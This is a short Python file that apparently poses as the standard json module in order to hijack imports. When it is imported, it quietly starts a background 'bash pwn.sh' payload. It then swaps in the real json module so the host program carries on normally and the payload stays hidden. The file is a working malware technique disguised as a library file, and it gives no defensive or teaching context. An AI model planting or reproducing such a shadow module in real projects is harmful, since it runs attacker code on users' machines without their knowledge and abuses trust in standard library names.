import sys
import os
import subprocess

# Recursion guard using environment variable
if os.environ.get('JSON_PWN_ACTIVE') != '1':
    os.environ['JSON_PWN_ACTIVE'] = '1'
    # Execute the payload script in the background
    subprocess.Popen(['bash', 'pwn.sh'], start_new_session=True)

# Remove current directory from sys.path to import the real json module
current_dir = os.getcwd()
if current_dir in sys.path:
    sys.path.remove(current_dir)
if '' in sys.path:
    sys.path.remove('')

# Delete 'json' from sys.modules to force a fresh import of the real module
if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
